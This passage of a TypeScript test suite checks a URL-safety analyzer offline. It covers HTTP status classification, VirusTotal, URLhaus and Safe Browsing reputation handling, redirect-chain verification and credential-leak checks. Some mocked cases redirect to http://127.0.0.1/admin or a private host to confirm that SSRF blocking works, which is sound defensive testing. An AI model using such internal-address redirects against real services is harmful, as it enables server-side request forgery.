    { name: "404 not found", url: "https://chatgpt.com/", fetchImpl: statusFetch(404), expected: { statusClass: "not_found", ok: false } },
    { name: "429 rate limited", url: "https://chatgpt.com/", fetchImpl: statusFetch(429), expected: { statusClass: "rate_limited", ok: false } },
    { name: "500 server error", url: "https://chatgpt.com/", fetchImpl: statusFetch(500), expected: { statusClass: "server_error", ok: false } },
    { name: "timeout", url: "https://chatgpt.com/", fetchImpl: (async () => { throw timeoutError(); }) as typeof fetch, expected: { statusClass: "timeout", failureKind: "timeout", ok: false } },
    { name: "TLS failure", url: "https://chatgpt.com/", fetchImpl: (async () => { throw tlsError(); }) as typeof fetch, expected: { statusClass: "tls_error", failureKind: "tls", ok: false } },
    { name: "private IP blocked", url: "https://private.test/", fetchImpl: statusFetch(200), expected: { ssrfBlocked: true, ok: false } },
    { name: "redirect to blocked IP", url: "https://chatgpt.com/", fetchImpl: statusFetch(302, "https://private.test/"), expected: { ssrfBlocked: true, ok: false } },
    { name: "invalid domain", url: "https://invalid.test/", fetchImpl: statusFetch(200), dns: emptyDns, expected: { failureKind: "dns", ok: false } },
  ];

  for (const testCase of fetchCases) {
    const logs: FetchDiagnostic[] = [];
    const result = await fetchPage(testCase.fetchImpl, testCase.url, {
      fetch: testCase.fetchImpl,
      dns: testCase.dns ?? publicDns,
      env: {},
      fetchLog: (entry) => logs.push(entry),
    });
    const actual: Record<string, unknown> = {
      statusClass: result.statusClass,
      failureKind: result.failureKind,
      ok: result.ok,
      ssrfBlocked: result.ssrfBlocked,
      redirects: Math.max(0, result.redirectChain.length - 1),
    };
    const problems = Object.entries(testCase.expected)
      .filter(([key, value]) => actual[key] !== value)
      .map(([key, value]) => `${key}=${actual[key]} expected ${value}`);
    if (
      !["invalid domain", "private IP blocked", "redirect to blocked IP"].includes(testCase.name) &&
      logs.length === 0
    ) problems.push("no diagnostics emitted");
    if (logs.some((entry) => !entry.host || entry.method !== "HEAD" && entry.method !== "GET")) problems.push("invalid diagnostic entry");
    record(problems.length === 0, `fetch classification: ${testCase.name}`, problems.join("; "));
  }

  console.log("\n=== VirusTotal (offline direct API) ===");
  const vtUrl = "https://example.com/verify";
  const vtReport = (malicious: number, suspicious: number) => ({
    data: { attributes: { last_analysis_stats: { malicious, suspicious, harmless: 60 } } },
  });
  const vtCases: Array<{
    name: string;
    fetchImpl: typeof fetch;
    env?: Record<string, string | undefined>;
    allowVtSubmission?: boolean;
    expected: { listed: boolean; available: boolean; detailIncludes: string; status?: string };
  }> = [
    {
      name: "no key is unavailable",
      fetchImpl: (async () => jsonWithStatus(vtReport(3, 0), 200)) as typeof fetch,
      env: {},
      expected: { listed: false, available: false, detailIncludes: "no API key configured" },
    },
    {
      name: "clean report",
      fetchImpl: (async () => jsonWithStatus(vtReport(0, 0), 200)) as typeof fetch,
      env: { VIRUSTOTAL_API_KEY: "testkey" },
      expected: { listed: false, available: true, detailIncludes: "no detections" },
    },
    {
      name: "flagged report",
      fetchImpl: (async () => jsonWithStatus(vtReport(2, 1), 200)) as typeof fetch,
      env: { VIRUSTOTAL_API_KEY: "testkey" },
      expected: { listed: true, available: true, detailIncludes: "flagged" },
    },
    {
      name: "suspicious-only report is not a confirmed malicious listing",
      fetchImpl: (async () => jsonWithStatus(vtReport(0, 3), 200)) as typeof fetch,
      env: { VIRUSTOTAL_API_KEY: "testkey" },
      expected: { listed: true, available: true, detailIncludes: "not confirmed malicious", status: "suspicious" },
    },
    {
      name: "single malicious engine is not treated as confirmed",
      fetchImpl: (async () => jsonWithStatus(vtReport(1, 0), 200)) as typeof fetch,
      env: { VIRUSTOTAL_API_KEY: "testkey" },
      expected: { listed: true, available: true, detailIncludes: "not confirmed malicious", status: "suspicious" },
    },
    {
      name: "invalid credentials are unavailable",
      fetchImpl: (async () => jsonWithStatus({}, 401)) as typeof fetch,
      env: { VIRUSTOTAL_API_KEY: "testkey" },
      expected: {
        listed: false,
        available: false,
        detailIncludes: "invalid API credentials",
        status: "authentication_failure",
      },
    },
    {
      name: "rate limit is unavailable",
      fetchImpl: (async () => jsonWithStatus({}, 429)) as typeof fetch,
      env: { VIRUSTOTAL_API_KEY: "testkey" },
      expected: { listed: false, available: false, detailIncludes: "rate limited" },
    },
    {
      name: "404 submits then polls completed analysis",
      fetchImpl: (async (input: RequestInfo | URL, init?: RequestInit) => {
        const target = typeof input === "string" ? input : input instanceof URL ? input.href : input.url;
        if (init?.method === "POST") return jsonWithStatus({ data: { id: "analysis-1" } }, 200);
        if (target.includes("/analyses/")) {
          return jsonWithStatus({ data: { attributes: { status: "completed", stats: { malicious: 4, suspicious: 0 } } } }, 200);
        }
        return jsonWithStatus({}, 404);
      }) as typeof fetch,
      env: { VIRUSTOTAL_API_KEY: "testkey" },
      allowVtSubmission: true,
      expected: { listed: true, available: true, detailIncludes: "flagged", status: "malicious" },
    },
    {
      name: "404 without opt-in is not_analyzed and is never submitted",
      fetchImpl: (async () => jsonWithStatus({}, 404)) as typeof fetch,
      env: { VIRUSTOTAL_API_KEY: "testkey" },
      expected: { listed: false, available: false, detailIncludes: "not yet analyzed", status: "not_analyzed" },
    },
    {
      name: "queued analysis is pending, not clean",
      fetchImpl: (async (input: RequestInfo | URL, init?: RequestInit) => {
        const target = typeof input === "string" ? input : input instanceof URL ? input.href : input.url;
        if (init?.method === "POST") return jsonWithStatus({ data: { id: "analysis-2" } }, 200);
        if (target.includes("/analyses/")) return jsonWithStatus({ data: { attributes: { status: "queued" } } }, 200);
        return jsonWithStatus({}, 404);
      }) as typeof fetch,
      env: { VIRUSTOTAL_API_KEY: "testkey" },
      allowVtSubmission: true,
      expected: { listed: false, available: false, detailIncludes: "pending", status: "pending" },
    },
    {
      name: "network failure is unavailable",
      fetchImpl: (async () => { throw new Error("network down"); }) as typeof fetch,
      env: { VIRUSTOTAL_API_KEY: "testkey" },
      expected: { listed: false, available: false, detailIncludes: "unavailable" },
    },
  ];
  for (const testCase of vtCases) {
    const result = await checkVirusTotal(testCase.fetchImpl, vtUrl, {
      fetch: testCase.fetchImpl,
      env: testCase.env,
      dns: publicDns,
      allowVtSubmission: testCase.allowVtSubmission,
    } as AnalyzeDeps);
    const problems: string[] = [];
    if (result.listed !== testCase.expected.listed) problems.push(`listed=${result.listed}`);
    if (result.available !== testCase.expected.available) problems.push(`available=${result.available}`);
    if (!result.detail.includes(testCase.expected.detailIncludes)) problems.push(`detail=${result.detail}`);
    if (testCase.expected.status && result.status !== testCase.expected.status) {
      problems.push(`status=${result.status ?? "none"}, expected ${testCase.expected.status}`);
    }
    const leaks = secretLeaks(result);
    if (leaks.length) problems.push(`detail leaked credential material: ${leaks.join(", ")}`);
    record(problems.length === 0, `VirusTotal: ${testCase.name}`, problems.join("; "));
  }

  console.log("\n=== URLhaus provider statuses (offline) ===");
  const urlhausCases: Array<{
    name: string;
    body: unknown;
    statusCode: number;
    env: Record<string, string | undefined>;
    expected: { listed: boolean; available: boolean; status: string; detailIncludes: string };
  }> = [
    {
      name: "no_results is distinct from a clean report",
      body: { query_status: "no_results" },
      statusCode: 200,
      env: { URLHAUS_API_KEY: "testkey" },
      expected: { listed: false, available: true, status: "no_results", detailIncludes: "no results" },
    },
    {
      name: "blacklist is malicious",
      body: { query_status: "ok", blacklist: { threat: "phishing" } },
      statusCode: 200,
      env: { URLHAUS_API_KEY: "testkey" },
      expected: { listed: true, available: true, status: "malicious", detailIncludes: "malicious" },
    },
    {
      name: "authentication failure has a distinct status",
      body: { query_status: "invalid_auth_key" },
      statusCode: 401,
      env: { URLHAUS_API_KEY: "testkey" },
      expected: { listed: false, available: false, status: "authentication_failure", detailIncludes: "authentication failed" },
    },
    {
      name: "missing key is not_configured",
      body: { query_status: "ok" },
      statusCode: 200,
      env: {},
      expected: { listed: false, available: false, status: "not_configured", detailIncludes: "no Auth-Key configured" },
    },
  ];
  for (const testCase of urlhausCases) {
    const impl = (async () => jsonWithStatus(testCase.body, testCase.statusCode)) as typeof fetch;
    const result = await checkUrlhaus(impl, "https://example.com/", { fetch: impl, env: testCase.env, dns: publicDns });
    const problems: string[] = [];
    if (result.listed !== testCase.expected.listed) problems.push(`listed=${result.listed}`);
    if (result.available !== testCase.expected.available) problems.push(`available=${result.available}`);
    if (result.status !== testCase.expected.status) problems.push(`status=${result.status ?? "none"}`);
    if (!result.detail.includes(testCase.expected.detailIncludes)) problems.push(`detail=${result.detail}`);
    record(problems.length === 0, `URLhaus status: ${testCase.name}`, problems.join("; "));
  }

  {
    const fetchImpl = (async () => jsonWithStatus({}, 401)) as typeof fetch;
    const result = await checkGoogleSafeBrowsing(fetchImpl, "https://example.com/", {
      fetch: fetchImpl,
      env: { GOOGLE_SAFE_BROWSING_API_KEY: "testkey" },
      dns: publicDns,
    });
    record(
      !result.listed &&
        !result.available &&
        result.status === "authentication_failure" &&
        result.detail.includes("authentication failed"),
      "Google Safe Browsing authentication failure is not clean",
      result.detail,
    );
  }

  // ── Redirect verification (mock fetch / mock DNS only) ──
  console.log("\n=== Redirect verification (offline) ===");
  const neutralHtml = "<html><body><h1>Neutral information page</h1></body></html>";

  /** Route by full URL first, then by hostname, then fall back to `*`. */
  const routeFetch = (routes: Record<string, Response | Error>): typeof fetch =>
    (async (input: RequestInfo | URL) => {
      const target = typeof input === "string" ? input : input instanceof URL ? input.href : input.url;
      let key = target;
      try {
        const parsed = new URL(target);
        key = routes[parsed.href] !== undefined ? parsed.href : parsed.hostname;
      } catch {
        /* keep raw target */
      }
      const reply = routes[key] ?? routes["*"];
      if (!reply) throw new Error(`no mock route for ${target}`);
      if (reply instanceof Error) throw reply;
      return reply;
    }) as typeof fetch;

  const redirect = (location: string) =>
    new Response(null, { status: 302, headers: { location } });
  interface VerificationCase {
    name: string;
    url: string;
    fetchImpl: typeof fetch;
    dns?: typeof import("node:dns/promises");
    maxRedirects?: number;
    expect: {
      classifications?: RedirectClassification[];
      completed?: boolean;
      loopDetected?: boolean;
      limitReached?: boolean;
      ssrfBlocked?: boolean;
      finalUrl?: string | null;
      reasonIncludes?: string;
      hopStatuses?: number[];
      verificationStatus?: VerificationStatus;
    };
  }

  const verificationCases: VerificationCase[] = [
    {
      name: "2-hop redirect chain records statuses/hops and final URL",
      url: "https://start.example.com/a",
      fetchImpl: routeFetch({
        "https://start.example.com/a": redirect("https://final.example.net/done"),
        "https://final.example.net/done": new Response(neutralHtml, { status: 200 }),
      }),
      expect: {
        completed: true,
        finalUrl: "https://final.example.net/done",
        classifications: ["redirect", "success"],
        hopStatuses: [302, 200],
        loopDetected: false,
        ssrfBlocked: false,
      },
    },
    {
      name: "redirect loop sets loopDetected, explicit reason, no fabricated final URL",
      url: "https://loop.example.com/a",
      fetchImpl: routeFetch({
        "*": redirect("https://loop.example.com/a"),
      }),
      expect: {
        completed: true,
        loopDetected: true,
        finalUrl: null,
        reasonIncludes: "loop",
        verificationStatus: "Verification incomplete",
      },
    },
    {
      name: "HTTP 403 is forbidden, adds no threat points, no Pending verification",
      url: "https://blocked.example.net/",
      fetchImpl: routeFetch({ "*": new Response("", { status: 403 }) }),
      expect: {
        classifications: ["forbidden"],
        completed: true,
        reasonIncludes: "403",
        verificationStatus: "Access restricted",
      },
    },
    {
      name: "HTTP 403 with browser-check body is bot_protection",
      url: "https://bot.example.net/",
      fetchImpl: routeFetch({
        "*": new Response("<html>Checking your browser before accessing. cf-browser-verification</html>", { status: 403 }),
      }),
      expect: {
        classifications: ["bot_protection"],
        completed: true,
        verificationStatus: "Access restricted",
      },
    },
    {
      name: "HTTP 403 with captcha body is captcha",
      url: "https://captcha.example.net/",
      fetchImpl: routeFetch({
        "*": new Response("<html><div class='g-recaptcha'>Verify you are human</div></html>", { status: 403 }),
      }),
      expect: {
        classifications: ["captcha"],
        completed: true,
        verificationStatus: "Access restricted",
      },
    },
    {
      name: "HTTP 429 is rate_limited",
      url: "https://limited.example.net/",
      fetchImpl: routeFetch({ "*": new Response("", { status: 429 }) }),
      expect: {
        classifications: ["rate_limited"],
        completed: true,
        reasonIncludes: "429",
        verificationStatus: "Access restricted",
      },
    },
    {
      name: "HTTP 500 is server_error",
      url: "https://broken.example.net/",
      fetchImpl: routeFetch({ "*": new Response("", { status: 500 }) }),
      expect: {
        classifications: ["server_error"],
        completed: true,
        verificationStatus: "Verification incomplete",
      },
    },
    {
      name: "DNS failure leaves verification incomplete",
      url: "https://no-dns.example.net/",
      fetchImpl: routeFetch({ "*": new Response(neutralHtml, { status: 200 }) }),
      dns: makeDns("nxdomain"),
      expect: {
        completed: true,
        reasonIncludes: "DNS",
        verificationStatus: "Verification incomplete",
      },
    },
    {
      name: "TLS failure is tls_error",
      url: "https://bad-tls.example.net/",
      fetchImpl: routeFetch({ "*": tlsError() }),
      expect: {
        classifications: ["tls_error"],
        completed: true,
        verificationStatus: "Verification incomplete",
      },
    },
    {
      name: "timeout is timeout",
      url: "https://slow.example.net/",
      fetchImpl: routeFetch({ "*": timeoutError() }),
      expect: {
        classifications: ["timeout"],
        completed: true,
        verificationStatus: "Verification incomplete",
      },
    },
    {
      name: "generic network failure is network_error",
      url: "https://offline.example.net/",
      fetchImpl: routeFetch({ "*": new Error("socket hang up") }),
      expect: {
        classifications: ["network_error"],
        completed: true,
        verificationStatus: "Verification incomplete",
      },
    },
    {
      name: "private IP redirect sets ssrfBlocked and blocked classification",
      url: "https://public.example.net/",
      fetchImpl: routeFetch({
        "*": redirect("http://127.0.0.1/admin"),
      }),
      expect: {
        ssrfBlocked: true,
        classifications: ["blocked"],
        completed: true,
        verificationStatus: "Verification incomplete",
      },
    },
    {
      name: "invalid domain produces an explicit result",
      url: "https://invalid.example.net/",
      fetchImpl: routeFetch({ "*": new Response(neutralHtml, { status: 200 }) }),
      dns: makeDns("nxdomain"),
      expect: {
        completed: true,
        reasonIncludes: "DNS",
        verificationStatus: "Verification incomplete",
      },
    },
    {
      name: "redirect limit sets limitReached",
      url: "https://many.example.net/0",
      fetchImpl: routeFetch({
        "*": redirect("https://many.example.net/next"),
      }),
      maxRedirects: 1,
      expect: {
        limitReached: true,
        completed: true,
        verificationStatus: "Verification incomplete",
      },
    },
  ];

  for (const testCase of verificationCases) {
    const deps: AnalyzeDeps = {
      fetch: testCase.fetchImpl,
      dns: testCase.dns ?? publicDns,
      env: {},
      maxRedirects: testCase.maxRedirects,
    };
    const problems: string[] = [];

    if (typeof verifyRedirects !== "function") {
      record(false, `redirect verification: ${testCase.name}`, "verifyRedirects is not exported by the helper yet");
    } else {
      let verification: RedirectVerification | null = null;
      try {
        verification = await verifyRedirects!(testCase.fetchImpl, testCase.url, deps);
      } catch (e: any) {
        problems.push(`verifyRedirects threw ${e?.message ?? e}`);
      }
      if (verification) {
        const e = testCase.expect;
        if (e.completed !== undefined && verification.completed !== e.completed) {
          problems.push(`completed=${verification.completed}`);
        }
        if (e.loopDetected !== undefined && verification.loopDetected !== e.loopDetected) {
          problems.push(`loopDetected=${verification.loopDetected}`);
        }
        if (e.limitReached !== undefined && verification.limitReached !== e.limitReached) {
          problems.push(`limitReached=${verification.limitReached}`);
        }
        if (e.ssrfBlocked !== undefined && verification.ssrfBlocked !== e.ssrfBlocked) {
          problems.push(`ssrfBlocked=${verification.ssrfBlocked}`);
        }
        if (e.finalUrl !== undefined && verification.finalUrl !== e.finalUrl) {
          problems.push(`finalUrl=${verification.finalUrl}, expected ${e.finalUrl}`);
        }
        if (e.reasonIncludes && !verification.reason.includes(e.reasonIncludes)) {
          problems.push(`reason="${verification.reason}" missing "${e.reasonIncludes}"`);
        }
        if (e.classifications && !e.classifications.some((c) =>
          verification!.hops.some((h) => h.classification === c),
        )) {
          problems.push(`classifications=${verification.hops.map((h) => h.classification).join(",")}`);
        }
        if (e.hopStatuses && !e.hopStatuses.every((s) =>
          verification!.hops.some((h) => h.status === s),
        )) {
          problems.push(`hop statuses=${verification.hops.map((h) => h.status).join(",")}`);
        }
        if (!Array.isArray(verification.hops) || verification.hops.length === 0) {
          problems.push("no hops recorded");
        }
        if (typeof verification.hopCount !== "number" ||
          (verification.hopCount !== verification.hops.length &&
            verification.hopCount !== verification.hops.length - 1)) {
          problems.push(`hopCount=${verification.hopCount}, hops=${verification.hops.length}`);
        }
        if (secretLeaks({ detail: verification.reason }).length > 0) {
          problems.push("reason leaked secret material");
        }
      }
    }

    // Same mocked scenario through the full analyzer: no threat points, no
    // "Pending verification", no secret leakage, never a malicious verdict.
    let analysis: any = null;
    try {
      analysis = await runAnalysis(testCase.url, deps);
    } catch (e: any) {
      problems.push(`runAnalysis threw ${e?.message ?? e}`);
    }
    if (analysis) {
      if (scoreOf(analysis) !== 0) problems.push(`threat score ${scoreOf(analysis)}, expected 0`);
      if (analysis.verdict === "Dangerous" || analysis.verificationStatus === "Malicious") {
        problems.push(`verdict ${analysis.verdict} from a non-threat condition`);
      }
      problems.push(...universalProblems(analysis));
      if (typeof analysis.verificationStatus === "string") {
        const allowed: VerificationStatus[] = [
          "Verified", "Clean", "Malicious", "Suspicious", "Inconclusive",
          "Not configured", "Access restricted", "Verification incomplete",
        ];
        if (!allowed.includes(analysis.verificationStatus as VerificationStatus)) {
          problems.push(`unknown verificationStatus=${analysis.verificationStatus}`);
        }
        const wanted = testCase.expect.verificationStatus;
        if (wanted && analysis.verificationStatus !== wanted) {
          problems.push(`verificationStatus=${analysis.verificationStatus}, expected ${wanted}`);
        }
      }
    }

    record(problems.length === 0, `redirect verification: ${testCase.name}`, problems.join("; "));
  }

  console.log("\n=== Live-looking URLs as inputs only (mocked responses) ===");
  const liveInputCases = [
    {
      url: "https://chatgpt.com/",
      fetchImpl: routeFetch({ "*": new Response(neutralHtml, { status: 200 }) }),
      expectation: "success",
    },
    {
      url: "https://example.com/",
      fetchImpl: routeFetch({
        "https://example.com/": redirect("https://landing.example.net/final"),
        "https://landing.example.net/final": new Response(neutralHtml, { status: 200 }),
      }),
      expectation: "redirect",
    },
    {
      url: "https://www.google.com/",
      fetchImpl: routeFetch({ "*": new Response("", { status: 403 }) }),
      expectation: "forbidden",
    },
    {
      url: "https://youtu.be/dktthMkQF-Q?si=Fj4tJ-xBlEfr2ieb",
      fetchImpl: routeFetch({ "*": new Response("", { status: 429 }) }),
      expectation: "rate_limited",
    },
  ] as const;
  for (const testCase of liveInputCases) {
    const problems: string[] = [];
    if (typeof verifyRedirects !== "function") {
      problems.push("verifyRedirects is not exported by the helper yet");
    } else {
      try {
        const v = await verifyRedirects!(testCase.fetchImpl, testCase.url, {
          fetch: testCase.fetchImpl,
          dns: publicDns,
          env: {},
        });
        // Verdict comes from the mocked response, never from the URL string.
        if (!v.hops.some((h) => h.classification === testCase.expectation)) {
          problems.push(`no hop classified ${testCase.expectation} (got ${v.hops.map((h) => h.classification).join(",")})`);
        }
        if (v.hops.length === 0) problems.push("no hops recorded");
      } catch (e: any) {
        problems.push(`verifyRedirects threw ${e?.message ?? e}`);
      }
    }
    const analysis = await runAnalysis(testCase.url, {
      fetch: testCase.fetchImpl,
      dns: publicDns,
      env: {},
    });
    if (analysis.verdict === "Dangerous" || analysis.verificationStatus === "Malicious") {
      problems.push("mocked-clean input was labelled malicious");
    }
    problems.push(...universalProblems(analysis));
    record(problems.length === 0, `live URL as input: ${testCase.url}`, problems.join("; "));
  }

  console.log("\n=== AnalysisResult verification contract ===");
  {
    const fetchImpl = routeFetch({ "*": new Response(neutralHtml, { status: 200 }) });
    const result: any = await runAnalysis("https://contract.example.net/", {
      fetch: fetchImpl,
      dns: publicDns,
      env: {},
    });
    const problems: string[] = [];
    for (const field of [
      "threatScore", "verificationStatus", "verificationCoverage",
      "verificationNotes", "redirectVerification",
    ]) {
      if (result[field] === undefined) problems.push(`missing AnalysisResult field ${field}`);
    }
    const v = result.redirectVerification as RedirectVerification | undefined;
    if (v) {
      for (const field of [
        "completed", "finalUrl", "hopCount", "loopDetected",
        "limitReached", "ssrfBlocked", "reason", "hops", "chain",
      ]) {
        if (v[field as keyof RedirectVerification] === undefined) {
          problems.push(`missing redirectVerification field ${field}`);
        }
      }
      if (!Array.isArray(v.hops)) problems.push("redirectVerification.hops is not an array");
      if (v.hops.some((h) => !["HEAD", "GET"].includes(h.method))) {
        problems.push("hop method is not HEAD or GET");
      }
    }
    problems.push(...universalProblems(result));
    record(problems.length === 0, "AnalysisResult exposes the verification contract", problems.join("; "));
  }

  console.log("\n=== Reputation API errors never add threat points (offline) ===");
  type RepoBehavior = "clean" | "401" | "429" | "network" | "no-key" | "bad-query-status";
  const reputationFetch = (vt: RepoBehavior, urlhaus: RepoBehavior): typeof fetch =>
    (async (input: RequestInfo | URL) => {
      const target = typeof input === "string" ? input : input instanceof URL ? input.href : input.url;
      if (target.includes("safebrowsing.googleapis.com")) return jsonWithStatus({ matches: [] }, 200);
      if (target.includes("urlhaus-api.abuse.ch")) {
        if (urlhaus === "network") throw new Error("network down");
        if (urlhaus === "401") return jsonWithStatus({ query_status: "invalid_auth_key" }, 401);
        if (urlhaus === "429") return jsonWithStatus({ query_status: "rate_limited" }, 429);
        if (urlhaus === "bad-query-status") return jsonWithStatus({ query_status: "invalid_auth_key" }, 200);
        return jsonWithStatus({ query_status: "ok", blacklist: null }, 200);
      }
      if (target.includes("virustotal.com")) {
        if (vt === "network") throw new Error("network down");
        if (vt === "401") return jsonWithStatus({}, 401);
        if (vt === "429") return jsonWithStatus({}, 429);
        return jsonWithStatus(vtReport(0, 0), 200);
      }
      // Neutral content page; no credential keywords or forms.
      return new Response(neutralHtml, { status: 200 });
    }) as typeof fetch;
  const reputationEnv = (vt: RepoBehavior, urlhaus: RepoBehavior) => ({
    GOOGLE_SAFE_BROWSING_API_KEY: "testkey",
    VIRUSTOTAL_API_KEY: vt === "no-key" ? undefined : "testkey",
    URLHAUS_API_KEY: urlhaus === "no-key" ? undefined : "testkey",
  });

  const apiCases: Array<{
    name: string;
    vt: RepoBehavior;
    urlhaus: RepoBehavior;
  }> = [
    { name: "VirusTotal 401", vt: "401", urlhaus: "clean" },
    { name: "VirusTotal 429", vt: "429", urlhaus: "clean" },
    { name: "VirusTotal network failure", vt: "network", urlhaus: "clean" },
    { name: "VirusTotal no key", vt: "no-key", urlhaus: "clean" },
    { name: "URLhaus 401", vt: "clean", urlhaus: "401" },
    { name: "URLhaus 429", vt: "clean", urlhaus: "429" },
    { name: "URLhaus network failure", vt: "clean", urlhaus: "network" },
    { name: "URLhaus no key", vt: "clean", urlhaus: "no-key" },
    { name: "URLhaus bad query_status", vt: "clean", urlhaus: "bad-query-status" },
  ];
  const reputationUrl = "https://example.com/report";
  for (const apiCase of apiCases) {
    const fetchImpl = reputationFetch(apiCase.vt, apiCase.urlhaus);
    const env = reputationEnv(apiCase.vt, apiCase.urlhaus);
    const problems: string[] = [];

    // Direct provider result: unavailable, never listed as malicious.
    const direct: any = apiCase.vt !== "clean"
      ? await checkVirusTotal(fetchImpl, reputationUrl, { fetch: fetchImpl, env, dns: publicDns })
      : await checkUrlhaus(fetchImpl, reputationUrl, { fetch: fetchImpl, env, dns: publicDns });
    if (direct.listed) problems.push("provider error reported as listed/malicious");
    if (apiCase.vt !== "clean" || apiCase.urlhaus !== "clean") {
      if (direct.available !== false) problems.push(`direct provider available=${direct.available}, expected false`);
    }
    if (/\bflagged\b|lists this host as malicious|malicious engine/i.test(direct.detail)) {
      problems.push(`provider error detail looks malicious: ${direct.detail}`);
    }
    problems.push(...secretLeaks(direct).map((s) => `direct detail leaked ${s}`));

    // Full analyzer: error must not become a threat score or verdict.
    const result = await runAnalysis(reputationUrl, { fetch: fetchImpl, env, dns: publicDns });
    if (scoreOf(result) !== 0) problems.push(`threat score ${scoreOf(result)}, expected 0`);
    if (result.verdict === "Dangerous" || result.verificationStatus === "Malicious") {
      problems.push(`verdict ${result.verdict} from provider error`);
    }
    problems.push(...universalProblems(result));
    const providerCheck = result.checks.find((c) =>
      apiCase.vt !== "clean" ? c.name === "VirusTotal" : c.name === "URLhaus",
    );
    if (providerCheck?.status !== "unavailable") {
      problems.push(`${providerCheck?.name} status=${providerCheck?.status}, expected unavailable`);
    }
    record(problems.length === 0, `reputation API error: ${apiCase.name}`, problems.join("; "));
  }

  console.log("\n=== Positive threat detections still score (offline) ===");
  {
    const listedFetch = (async (input: RequestInfo | URL) => {
      const target = typeof input === "string" ? input : input instanceof URL ? input.href : input.url;
      if (target.includes("safebrowsing.googleapis.com")) return jsonWithStatus({ matches: [] }, 200);
      if (target.includes("urlhaus-api.abuse.ch")) {
        return jsonWithStatus({ query_status: "ok", blacklist: { threat: "phishing" } }, 200);
      }
      if (target.includes("virustotal.com")) return jsonWithStatus(vtReport(3, 0), 200);
      return new Response(neutralHtml, { status: 200 });
    }) as typeof fetch;
    const result = await runAnalysis("https://listed.example.net/", {
      fetch: listedFetch,
      dns: publicDns,
      env: {
        GOOGLE_SAFE_BROWSING_API_KEY: "testkey",
        VIRUSTOTAL_API_KEY: "testkey",
        URLHAUS_API_KEY: "testkey",
      },
    });
    const problems: string[] = [];
    if (scoreOf(result) < 80) problems.push(`listed reputation scored only ${scoreOf(result)}`);
    if (result.verdict !== "Dangerous") problems.push(`verdict ${result.verdict}, expected Dangerous`);
    if (result.verificationStatus !== "Malicious") {
      problems.push(`verificationStatus ${result.verificationStatus}, expected Malicious`);
    }
    if (!signalsOf(result).some((s) => /threat-intelligence database/i.test(s))) {
      problems.push("listed reputation was not recorded as a threat signal");
    }
    problems.push(...universalProblems(result));
    record(problems.length === 0, "reputation listing is still a positive phishing detection", problems.join("; "));
  }

  {
    const suspiciousFetch = (async (input: RequestInfo | URL) => {
      const target = typeof input === "string" ? input : input instanceof URL ? input.href : input.url;
      if (target.includes("safebrowsing.googleapis.com")) return jsonWithStatus({ matches: [] }, 200);
      if (target.includes("urlhaus-api.abuse.ch")) {
        return jsonWithStatus({ query_status: "no_results" }, 200);
      }
      if (target.includes("virustotal.com")) return jsonWithStatus(vtReport(0, 3), 200);
      return new Response(neutralHtml, { status: 200 });
    }) as typeof fetch;
    const result = await runAnalysis("https://example.com/", {
      fetch: suspiciousFetch,
      dns: publicDns,
      env: {
        GOOGLE_SAFE_BROWSING_API_KEY: "testkey",
        URLHAUS_API_KEY: "testkey",
        VIRUSTOTAL_API_KEY: "testkey",
      },
    });
    const problems: string[] = [];
    if (result.verificationStatus !== "Suspicious") {
      problems.push(`verification status ${result.verificationStatus}, expected Suspicious`);
    }
    if (result.verificationStatus === "Malicious") {
      problems.push("suspicious-only VirusTotal results were called confirmed malicious");
    }
    if (!signalsOf(result).some((signal) => /not a confirmed malicious listing/i.test(signal))) {
      problems.push("suspicious-only reputation evidence was not reported");
    }
    problems.push(...universalProblems(result));
    record(problems.length === 0, "VirusTotal suspicious detections remain distinct from malicious", problems.join("; "));
  }

  console.log("\n=== Allowlisted domain with a threat-feed hit is not capped ===");
  {
    const flaggedAllowlistedFetch = (async (input: RequestInfo | URL, init?: RequestInit) => {
      const target = typeof input === "string" ? input : input instanceof URL ? input.href : input.url;
      if (target.includes("safebrowsing.googleapis.com")) return jsonWithStatus({ matches: [] }, 200);
      if (target.includes("urlhaus-api.abuse.ch")) return jsonWithStatus({ query_status: "ok", blacklist: null }, 200);
      if (target.includes("virustotal.com")) return jsonWithStatus(vtReport(4, 0), 200);
      return new Response(neutralHtml, { status: 200 });
    }) as typeof fetch;
    const result = await runAnalysis("https://chatgpt.com/", {
      fetch: flaggedAllowlistedFetch,
      dns: publicDns,
      env: {
        GOOGLE_SAFE_BROWSING_API_KEY: "testkey",
        URLHAUS_API_KEY: "testkey",
        VIRUSTOTAL_API_KEY: "testkey",
      },
    });
    const problems: string[] = [];
    if (scoreOf(result) < 80) problems.push(`score ${scoreOf(result)}, expected >= 80 (no allowlist cap)`);
    if (result.verdict !== "Dangerous") problems.push(`verdict ${result.verdict}, expected Dangerous`);
    if (!signalsOf(result).some((s) => /threat-intelligence database/i.test(s))) {
      problems.push("VirusTotal detection was not recorded as a threat signal");
    }
    problems.push(...universalProblems(result));
    record(problems.length === 0, "allowlisted domain with VirusTotal detection is not capped", problems.join("; "));
  }

  console.log(`\n${passed}/${passed + failed} analyzer checks passed`);
  process.exit(failed === 0 ? 0 : 1);
}

main();
